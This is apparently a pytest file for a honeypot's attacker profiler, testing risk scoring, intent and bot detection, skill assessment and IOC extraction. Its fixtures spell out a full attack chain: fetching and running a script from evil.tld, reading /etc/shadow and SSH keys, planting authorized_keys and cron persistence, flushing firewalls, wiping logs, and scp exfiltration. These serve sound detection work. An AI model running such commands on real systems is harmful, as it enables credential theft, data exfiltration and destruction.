"""Tests for attacker profiling, risk scoring and IOC extraction."""

from datetime import datetime, timedelta, timezone

import pytest

from honeymind.intelligence.attacker_profiler import (
    AttackerProfiler,
    extract_iocs,
)
from honeymind.intelligence.session_logger import CommandEvent, Session


def make_session(commands, gap=2.0, src_ip="203.0.113.44", root=False):
    """Build a session whose command timestamps are `gap` seconds apart."""
    base = datetime(2024, 6, 15, 14, 0, 0, tzinfo=timezone.utc)
    s = Session(src_ip=src_ip, started_at=base.isoformat())
    s.commands = [
        CommandEvent(
            ts=(base + timedelta(seconds=i * gap)).isoformat(),
            command=c,
            output="",
            handled_by="cache",
            latency_ms=1.0,
        )
        for i, c in enumerate(commands)
    ]
    s.escalated_to_root = root
    s.ended_at = (base + timedelta(seconds=len(commands) * gap)).isoformat()
    return s


@pytest.fixture
def profiler():
    return AttackerProfiler()


class TestRiskScoring:
    def test_benign_session_scores_low(self, profiler):
        p = profiler.profile(make_session(["echo hi", "pwd", "cd /tmp"]))
        assert p.risk_level == "Low" and p.risk_score < 25

    def test_full_killchain_scores_critical(self, profiler):
        p = profiler.profile(
            make_session(
                [
                    "whoami",
                    "cat /etc/shadow",
                    "wget http://evil.tld/x.sh",
                    "chmod +x x.sh",
                    "./x.sh",
                    "crontab -e",
                    "echo key >> ~/.ssh/authorized_keys",
                    "iptables -F",
                    "history -c",
                    "rm -rf /var/log/auth.log",
                    "scp loot.tar.gz root@1.2.3.4:/tmp/",
                ],
                root=True,
            )
        )
        assert p.risk_level == "Critical" and p.risk_score >= 75

    def test_score_is_capped_at_100(self, profiler):
        p = profiler.profile(make_session(["rm -rf /"] * 60, root=True))
        assert p.risk_score <= 100

    def test_every_indicator_carries_evidence(self, profiler):
        p = profiler.profile(
            make_session(["cat /etc/shadow", "wget http://evil.tld/x", "crontab -e"])
        )
        assert p.indicators
        assert all(i.points > 0 and i.label for i in p.indicators)

    def test_indicators_sum_to_the_score(self, profiler):
        p = profiler.profile(make_session(["whoami", "cat /etc/shadow"]))
        assert p.risk_score == min(100, sum(i.points for i in p.indicators))

    def test_recon_alone_is_not_critical(self, profiler):
        """Looking around is expected; it must not max out the score."""
        p = profiler.profile(
            make_session(
                [
                    "whoami",
                    "id",
                    "pwd",
                    "ls",
                    "uname -a",
                    "hostname",
                    "ps aux",
                ]
            )
        )
        assert p.risk_level in ("Low", "Medium")


class TestIntent:
    def test_credential_theft_detected(self, profiler):
        p = profiler.profile(make_session(["cat /etc/shadow", "cat ~/.ssh/id_rsa"]))
        assert "Credential Theft" in p.intents

    def test_recon_is_not_primary_when_more_happened(self, profiler):
        p = profiler.profile(make_session(["whoami", "uname -a", "cat /etc/shadow"]))
        assert p.primary_intent != "Reconnaissance"

    def test_recon_is_primary_when_alone(self, profiler):
        p = profiler.profile(make_session(["whoami", "uname -a", "ps aux"]))
        assert p.primary_intent == "Reconnaissance"

    def test_download_alone_is_not_botnet_recruitment(self, profiler):
        """Botnet classification needs download *and* persistence."""
        p = profiler.profile(make_session(["wget http://evil.tld/x.sh"]))
        assert "Botnet Recruitment" not in p.intents


class TestAutomationDetection:
    def test_fast_uniform_pacing_reads_as_a_bot(self, profiler):
        p = profiler.profile(
            make_session(["whoami", "id", "uname -a", "ls", "pwd", "ps aux"], gap=0.1)
        )
        assert p.automated is True

    def test_human_pacing_is_not_flagged(self, profiler):
        base = datetime(2024, 6, 15, 14, 0, 0, tzinfo=timezone.utc)
        s = Session(src_ip="1.2.3.4", started_at=base.isoformat())
        # Irregular gaps, the way a person actually types and reads.
        offsets = [0, 3.1, 4.4, 11.2, 13.0, 22.7, 24.1, 38.9]
        s.commands = [
            CommandEvent(
                ts=(base + timedelta(seconds=o)).isoformat(),
                command=c,
                output="",
                handled_by="cache",
                latency_ms=1.0,
            )
            for o, c in zip(
                offsets,
                [
                    "whoami",
                    "ls",
                    "cd /var",
                    "ls -la",
                    "cat /etc/passwd",
                    "ps aux",
                    "id",
                    "uname -a",
                ],
            )
        ]
        s.ended_at = (base + timedelta(seconds=40)).isoformat()
        assert profiler.profile(s).automated is False

    def test_short_session_is_not_judged(self, profiler):
        p = profiler.profile(make_session(["whoami"], gap=0.01))
        assert p.automated is False


class TestSkillAssessment:
    def test_tradecraft_reads_as_advanced(self, profiler):
        p = profiler.profile(
            make_session(
                [
                    "whoami",
                    "cat /etc/shadow",
                    "base64 /etc/passwd",
                    "history -c",
                    "iptables -F",
                    "systemd-detect-virt",
                    "setenforce 0",
                    "nmap -sV 10.0.0.0/24",
                    "./linpeas.sh",
                    "crontab -e",
                    "useradd bd",
                    "rm -rf /var/log/syslog",
                ],
                gap=8.0,
                root=True,
            )
        )
        assert p.skill_level == "Advanced"

    def test_trivial_session_reads_as_script_kiddie(self, profiler):
        p = profiler.profile(make_session(["whoami", "ls"], gap=5.0))
        assert p.skill_level == "Script Kiddie"

    def test_reasons_are_always_given(self, profiler):
        p = profiler.profile(make_session(["whoami"]))
        assert p.skill_reasons


class TestIOCExtraction:
    def test_public_ip_extracted(self):
        iocs = extract_iocs(["scp loot.tar.gz root@185.220.101.44:/tmp/"])
        assert "185.220.101.44" in iocs["ipv4"]

    def test_private_ip_is_not_an_ioc(self):
        iocs = extract_iocs(["ssh deploy@10.0.3.51", "ping 192.168.1.1"])
        assert "ipv4" not in iocs or not iocs["ipv4"]

    def test_url_extracted(self):
        iocs = extract_iocs(["wget http://evil.tld/payload.sh"])
        assert "http://evil.tld/payload.sh" in iocs["url"]

    def test_hash_extracted(self):
        iocs = extract_iocs(["echo " + "a" * 64])
        assert iocs["sha256"] == ["a" * 64]

    def test_nothing_from_benign_commands(self):
        assert extract_iocs(["whoami", "ls -la", "pwd"]) == {}


class TestSummary:
    def test_summary_mentions_risk_and_origin(self, profiler):
        s = make_session(["whoami", "cat /etc/shadow"], src_ip="203.0.113.9")
        p = profiler.profile(s)
        assert "203.0.113.9" in p.summary and p.risk_level in p.summary

    def test_summary_notes_root(self, profiler):
        p = profiler.profile(make_session(["sudo su"], root=True))
        assert "root" in p.summary.lower()
